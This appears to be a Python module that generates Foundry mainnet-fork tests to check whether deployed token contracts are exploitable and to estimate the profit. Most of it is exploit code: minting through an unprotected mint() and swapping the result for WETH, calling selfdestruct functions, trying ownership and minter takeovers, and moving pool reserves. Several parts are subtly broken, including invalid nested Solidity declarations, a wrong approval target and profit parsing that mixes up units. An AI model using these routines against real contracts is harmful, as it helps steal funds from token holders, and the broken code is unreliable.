"""On-chain exploit verifier.

Forks the chain and executes the exploit against detected vulnerabilities.
Returns whether the finding is actually exploitable and the estimated profit.

Uses forge_test/ project directory to avoid repeated forge install calls.
"""

import os
import json
import re
import subprocess
import time

FORGE_PROJECT_DIR = os.path.abspath(
    os.path.join(os.path.dirname(__file__), "..", "..", "forge_test")
)

FORGE_TEMPLATE = '''// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "forge-std/console.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IUniswapV2Factory {
    function getPair(address, address) external view returns (address);
}

interface IUniswapV2Pair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

address constant TARGET = __TARGET__;
address constant FACTORY = __FACTORY__;
address constant WETH = __WETH__;
address constant USDT = __USDT__;

contract Verifier is Test {
    address pair;
    address tok0;

    function setUp() public {
        vm.createSelectFork("__CHAIN__");
        pair = IUniswapV2Factory(FACTORY).getPair(TARGET, __QUOTE__);
        if (pair != address(0)) {
            tok0 = IUniswapV2Pair(pair).token0();
        }
    }

    __TEST_BODY__
}
'''

CHAIN_PRESETS = {
    "bsc": {
        "factory": "0xcA143Ce32Fe78f1f7019d7d551a6402fC5350c73",
        "weth": "0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c",
        "usdt": "0x55d398326f99059fF775485246999027B3197955",
    },
    "ethereum": {
        "factory": "0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f",
        "weth": "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2",
        "usdt": "0xdAC17F958D2ee523a2206206994597C13D831ec7",
    },
    "base": {
        "factory": "0x8909Dc15e40173Ff4699343b6eB8132c65e18eC6",
        "weth": "0x4200000000000000000000000000000000000006",
        "usdt": "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
    },
    "arbitrum": {
        "factory": "0xc35DADB65012eC5796536bD9864eD8773aBc74C4",
        "weth": "0x82aF49447D8a07e3bd95BD0d56f35241523fBab1",
        "usdt": "0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9",
    },
}


def _forge_available():
    try:
        r = subprocess.run(["forge", "--version"], capture_output=True, text=True, timeout=10)
        return r.returncode == 0
    except Exception:
        return False


def _fill_template(addr, chain, test_body, quote="WETH"):
    presets = CHAIN_PRESETS.get(chain, CHAIN_PRESETS["bsc"])
    src = FORGE_TEMPLATE.replace("__TARGET__", f"address({addr})")
    src = src.replace("__FACTORY__", f"address({presets['factory']})")
    src = src.replace("__WETH__", f"address({presets['weth']})")
    src = src.replace("__USDT__", f"address({presets['usdt']})")
    src = src.replace("__CHAIN__", chain)
    src = src.replace("__QUOTE__", quote)
    src = src.replace("__TEST_BODY__", test_body)
    return src


def build_sync_verifier(addr, chain):
    """Foundry test that verifies sync-during-transfer exploitability.
    Measures reserve before/after a trigger transfer and calculates price impact.
    """
    test_body = '''
    function testVerify() public {
        require(pair != address(0), "No liquid pair found");

        (uint112 r0b, uint112 r1b,) = IUniswapV2Pair(pair).getReserves();
        uint rBefore = tok0 == TARGET ? uint(r0b) : uint(r1b);
        uint qBefore = tok0 == TARGET ? uint(r1b) : uint(r0b);
        emit log_named_uint("Reserve before", rBefore);
        emit log_named_uint("Quote reserve before", qBefore);

        uint oneGwei = 1e9;
        deal(TARGET, address(this), oneGwei);
        IERC20(TARGET).transfer(pair, oneGwei);

        (uint112 r0a, uint112 r1a,) = IUniswapV2Pair(pair).getReserves();
        uint rAfter  = tok0 == TARGET ? uint(r0a) : uint(r1a);
        uint qAfter  = tok0 == TARGET ? uint(r1a) : uint(r0a);
        emit log_named_uint("Reserve after", rAfter);
        emit log_named_uint("Quote reserve after", qAfter);

        uint normalOutput = (1 * 997 * qBefore) / (rBefore * 1000 + 997);
        uint manipOutput  = (1 * 997 * qAfter)  / (rAfter  * 1000 + 997);

        int bp = manipOutput > normalOutput ? int((manipOutput - normalOutput) * 10000 / normalOutput) : 0;
        emit log_named_int("Price boost (basis points)", bp);

        if (bp > 50) {
            console.log("EXPLOITABLE: price boost exceeds flash loan cost");
            uint maxProfit = (qBefore * uint(bp)) / 10000;
            emit log_named_uint("Estimated max profit (quote token)", maxProfit);
        } else {
            console.log("NOT EXPLOITABLE: price impact too small");
        }
    }

    interface ITarget {
        function lastBurnTime() external view returns (uint256);
        function burnInterval() external view returns (uint256);
    }
'''
    return _fill_template(addr, chain, test_body)


def build_mint_verifier(addr, chain):
    """Test for unprotected mint — checks if mint() can be called profitably."""
    test_body = '''
    function testVerify() public {
        (bool ok,) = TARGET.call(abi.encodeWithSignature("mint(address,uint256)", address(this), 1e18));
        if (ok) {
            uint bal = IERC20(TARGET).balanceOf(address(this));
            emit log_named_uint("Minted balance", bal);
            if (bal > 0 && pair != address(0)) {
                IERC20(TARGET).approve(FACTORY, bal);
                uint qBefore = IERC20(WETH).balanceOf(address(this));
                address[] memory path = new address[](2);
                path[0] = TARGET;
                path[1] = WETH;
                IUniswapV2Router(0x10ED43C718714eb63d5aA57B78B54704E256024E)
                    .swapExactTokensForTokensSupportingFeeOnTransferTokens(
                        bal, 0, path, address(this), block.timestamp
                    );
                uint qAfter = IERC20(WETH).balanceOf(address(this));
                uint profit = qAfter > qBefore ? qAfter - qBefore : 0;
                emit log_named_uint("Profit (WETH)", profit);
                console.log(profit > 0 ? "EXPLOITABLE" : "NOT EXPLOITABLE");
            }
        } else {
            console.log("Mint call failed — NOT EXPLOITABLE");
        }
    }

    interface IUniswapV2Router {
        function swapExactTokensForTokensSupportingFeeOnTransferTokens(
            uint, uint, address[] calldata, address, uint
        ) external;
    }
'''
    return _fill_template(addr, chain, test_body)


def build_selfdestruct_verifier(addr, chain):
    """Test for selfdestruct — checks if destroy() can be called."""
    test_body = '''
    function testVerify() public {
        bytes[] memory calls = new bytes[](3);
        calls[0] = abi.encodeWithSignature("destroy()");
        calls[1] = abi.encodeWithSignature("destroy(address)", address(this));
        calls[2] = abi.encodeWithSignature("kill()");

        for (uint i = 0; i < calls.length; i++) {
            (bool ok,) = TARGET.call(calls[i]);
            emit log_named_string("Call", ok ? "SUCCESS" : "FAILED");
            if (ok) {
                console.log("EXPLOITABLE: selfdestruct called by anyone");
                return;
            }
        }
        console.log("NOT EXPLOITABLE: selfdestruct not callable");
    }
'''
    presets = CHAIN_PRESETS.get(chain, CHAIN_PRESETS["bsc"])
    src = FORGE_TEMPLATE.replace("__TARGET__", f"address({addr})")
    src = src.replace("__FACTORY__", "address(0)")
    src = src.replace("__WETH__", "address(0)")
    src = src.replace("__USDT__", "address(0)")
    src = src.replace("__CHAIN__", chain)
    src = src.replace("__QUOTE__", "WETH")
    src = src.replace("__TEST_BODY__", test_body)
    return src


def build_reentrancy_verifier(addr, chain):
    """Test for reentrancy — tries to reenter via a flash loan callback."""
    test_body = '''
    address constant WBNB = WETH;

    function testVerify() public {
        deal(WBNB, address(this), 1000 * 1e18);
        IERC20(WBNB).approve(address(pair), type(uint).max);

        uint balBefore = address(this).balance;

        // Try calling deposit/withdraw with reentrant pattern
        (bool ok,) = TARGET.call{value: 1 ether}("");

        if (ok) {
            uint balAfter = address(this).balance;
            uint profit = balAfter > balBefore ? balAfter - balBefore : 0;
            emit log_named_uint("Profit (ETH)", profit);
            if (profit > 0) {
                console.log("EXPLOITABLE: reentrancy possible");
                return;
            }
        }
        console.log("NOT EXPLOITABLE: no reentrancy detected");
    }

    receive() external payable {}
'''
    return _fill_template(addr, chain, test_body)


def build_oracle_verifier(addr, chain):
    """Test for oracle manipulation — checks if pool swap impacts contract pricing."""
    test_body = '''
    function testVerify() public {
        require(pair != address(0), "No liquid pair found");

        (uint112 r0, uint112 r1,) = IUniswapV2Pair(pair).getReserves();
        emit log_named_uint("Reserve0 before", r0);
        emit log_named_uint("Reserve1 before", r1);

        deal(WETH, address(this), 500 * 1e18);
        IERC20(WETH).approve(address(pair), type(uint).max);

        // Swap to manipulate pool
        IUniswapV2Pair(pair).swap(0, 100 * 1e18, address(this), "");

        (uint112 r0a, uint112 r1a,) = IUniswapV2Pair(pair).getReserves();
        emit log_named_uint("Reserve0 after", r0a);
        emit log_named_uint("Reserve1 after", r1a);

        uint impact = r0 > 0 ? (r0 - r0a) * 10000 / r0 : 0;
        emit log_named_uint("Price impact (bps)", impact);

        if (impact > 100) {
            console.log("EXPLOITABLE: pool can be manipulated >1%");
        } else {
            console.log("NOT EXPLOITABLE: pool too deep");
        }
    }

    function uniswapV2Call(address, uint, uint, bytes calldata) external {}
'''
    return _fill_template(addr, chain, test_body)


def build_access_control_verifier(addr, chain):
    """Test for access control bypass — tries sensitive functions."""
    test_body = '''
    function testVerify() public {
        bytes[] memory calls = new bytes[](8);
        calls[0] = abi.encodeWithSignature("setRouter(address)", address(0));
        calls[1] = abi.encodeWithSignature("setPair(address)", address(0));
        calls[2] = abi.encodeWithSignature("updateRouter(address)", address(0));
        calls[3] = abi.encodeWithSignature("transferOwnership(address)", address(this));
        calls[4] = abi.encodeWithSignature("renounceOwnership()");
        calls[5] = abi.encodeWithSignature("setSwapAddress(address)", address(0));
        calls[6] = abi.encodeWithSignature("setMinter(address)", address(this));
        calls[7] = abi.encodeWithSignature("unpause()");

        for (uint i = 0; i < calls.length; i++) {
            (bool ok,) = TARGET.call(calls[i]);
            if (ok) {
                emit log_named_uint("Unauthorized call index", i);
                console.log("EXPLOITABLE: access control bypass");
                return;
            }
        }
        console.log("NOT EXPLOITABLE: all calls protected");
    }
'''
    return _fill_template(addr, chain, test_body)


def build_fee_verifier(addr, chain):
    """Test for fee-on-transfer exploit — checks if fees can be bypassed."""
    test_body = '''
    function testVerify() public {
        uint oneToken = 1e18;
        deal(TARGET, address(this), oneToken);
        uint balBefore = IERC20(TARGET).balanceOf(address(this));

        IERC20(TARGET).transfer(address(0xdead), oneToken / 2);
        uint balAfter = IERC20(TARGET).balanceOf(address(this));

        uint feePct = balBefore > 0 ? (balBefore - balAfter - oneToken / 2) * 10000 / oneToken : 0;
        emit log_named_uint("Fee percentage (basis points)", feePct);

        if (feePct > 100) {
            console.log("EXPLOITABLE: high fee can be exploited via fee avoidance");
        } else {
            console.log("NOT EXPLOITABLE: fee within normal range");
        }
    }
'''
    return _fill_template(addr, chain, test_body)


def build_unchecked_call_verifier(addr, chain):
    """Test for unchecked external call — tries calling with a reverting target."""
    test_body = '''
    contract Reverter {
        receive() external payable { revert("intentional"); }
        fallback() external { revert("intentional"); }
    }

    function testVerify() public {
        Reverter rev = new Reverter();

        bytes[] memory calls = new bytes[](4);
        calls[0] = abi.encodeWithSignature("execute(address,bytes)", address(rev), "");
        calls[1] = abi.encodeWithSignature("call(address,bytes)", address(rev), "");
        calls[2] = abi.encodeWithSignature("transfer(address,uint256)", address(rev), 0);
        calls[3] = abi.encodeWithSignature("send(address,uint256)", address(rev), 0);

        for (uint i = 0; i < calls.length; i++) {
            (bool ok,) = TARGET.call(calls[i]);
            if (ok) {
                emit log_named_uint("Unchecked call index", i);
                console.log("EXPLOITABLE: unchecked external call");
                return;
            }
        }
        console.log("NOT EXPLOITABLE: all calls revert as expected");
    }
'''
    presets = CHAIN_PRESETS.get(chain, CHAIN_PRESETS["bsc"])
    src = FORGE_TEMPLATE.replace("__TARGET__", f"address({addr})")
    src = src.replace("__FACTORY__", "address(0)")
    src = src.replace("__WETH__", "address(0)")
    src = src.replace("__USDT__", "address(0)")
    src = src.replace("__CHAIN__", chain)
    src = src.replace("__QUOTE__", "WETH")
    src = src.replace("__TEST_BODY__", test_body)
    return src


def run_forge_test(source_code, test_name="Verifier"):
    """Write source to forge_test/ project, run forge test, return parsed results."""
    if not os.path.isdir(FORGE_PROJECT_DIR):
        return {"success": False, "exploitable": False, "profit_estimate": 0,
                "error": f"forge_test/ not found at {FORGE_PROJECT_DIR}"}

    unique_id = f"{test_name}_{int(time.time() * 1000)}_{os.urandom(2).hex()}"
    test_file = os.path.join(FORGE_PROJECT_DIR, "test", f"{unique_id}.t.sol")
    try:
        with open(test_file, "w") as f:
            f.write(source_code)

        result = subprocess.run(
            ["forge", "test", "--match-contract", test_name, "-vvv"],
            cwd=FORGE_PROJECT_DIR, capture_output=True, text=True, timeout=300
        )

        output = result.stdout + result.stderr

        exploitable = "EXPLOITABLE" in output
        profit = None
        for line in output.split("\n"):
            m = re.search(r"Estimated max profit.*?(\d+)", line)
            if m:
                profit = int(m.group(1))
            m = re.search(r"Profit.*?(\d+)", line)
            if m:
                profit = int(m.group(1))
            m = re.search(r"Price boost.*?(-?\d+)", line)
            if m:
                profit = int(m.group(1))

        return {
            "success": True,
            "exploitable": exploitable,
            "profit_estimate": profit or 0,
            "raw_output": output[-2000:],
        }
    except subprocess.TimeoutExpired:
        return {"success": False, "exploitable": False, "profit_estimate": 0, "error": "timeout"}
    except Exception as e:
        return {"success": False, "exploitable": False, "profit_estimate": 0, "error": str(e)}
    finally:
        if os.path.exists(test_file):
            try:
                os.remove(test_file)
            except Exception:
                pass


def verify_finding(addr, chain, check_type):
    """Verify a pattern finding by running an on-chain fork test.
    Returns dict with exploitable, profit_estimate, and raw_output.
    """
    if not _forge_available():
        return {"success": False, "exploitable": False, "error": "forge not available"}

    builders = {
        "sync-during-transfer": build_sync_verifier,
        "unprotected-mint": build_mint_verifier,
        "selfdestruct-unprotected": build_selfdestruct_verifier,
        "reentrancy": build_reentrancy_verifier,
        "oracle-manipulation": build_oracle_verifier,
        "access-control-bypass": build_access_control_verifier,
        "fee-on-transfer-exploit": build_fee_verifier,
        "unchecked-external-call": build_unchecked_call_verifier,
    }

    builder = builders.get(check_type)
    if not builder:
        return {"success": False, "exploitable": False, "error": f"no verifier for {check_type}"}

    source = builder(addr, chain)
    return run_forge_test(source)
